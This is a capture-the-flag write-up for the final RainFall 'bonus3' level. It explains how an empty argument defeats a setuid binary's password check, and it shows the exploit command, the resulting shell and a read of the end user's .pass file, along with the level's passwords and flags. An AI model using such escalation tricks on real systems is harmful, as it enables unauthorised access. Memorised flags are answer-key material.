# bonus3

| | |
| --- | --- |
| login | `bonus3` / `71d449df0f960b36e0055eb58c14d0f5d0ddc0b35328d657f91cf0df15910587` (bonus2's flag) |
| next pass (end) | `3321b6f81659f9a71c76616f606e4b50189cecfea611393d5d649f75e157353c` |

Last one, setuid end. No overflow here, just a logic slip (see `source.c`).

```
 8048513:  call fopen           ; fopen("/home/user/end/.pass", "r")
 804856f:  call fread           ; fread(buf, 1, 0x42, fp)      66 bytes of the pass
 8048574:  mov BYTE [esp+0x59],0 ; buf[65] = 0
 8048584:  call atoi            ; n = atoi(argv[1])
 8048589:  mov BYTE [esp+eax+0x18],0 ; buf[n] = 0
 80485b3:  call fread           ; fread(buf+0x42, 1, 0x41, fp) next 65 bytes
 80485da:  call strcmp          ; strcmp(buf, argv[1]) == 0 ?
 80485fa:  call execl           ; execl("/bin/sh", "sh", 0)
```

It reads end's password into `buf`, then writes a NUL at `buf[atoi(argv[1])]`, and spawns a
shell only if `buf` equals `argv[1]`. Normally you'd have to *know* the password to make
`strcmp` return 0, and the one argument serves double duty as both the index and the thing
compared.

That double duty is the hole. Pass an **empty** argument:

- `atoi("")` is `0`, so `buf[0] = 0` and `buf` becomes the empty string.
- `argv[1]` is already the empty string.
- `strcmp("", "")` is `0`, so `execl("/bin/sh", "sh", 0)` runs as end.

The real password never matters; I just truncate it to nothing and hand in nothing to match.

```bash
bonus3@RainFall:~$ ./bonus3 ""
id
uid=2013(bonus3) gid=2013(bonus3) euid=2014(end) ...
cat /home/user/end/.pass
3321b6f81659f9a71c76616f606e4b50189cecfea611393d5d649f75e157353c
```

That's end's flag, and `end` is the finish line: its `end` "binary" is just a
`Congratulations` message, no further user. `Ressources/exploit.sh` is the one-liner.

After nine overflows and three bonuses, the final boss is a pair of empty double quotes. Of
course it is. Some scars really don't heal. No smash, no shellcode, you hand it nothing and it
folds. I looked for the catch far longer than I'll admit. There is no catch. Type nothing. Win.
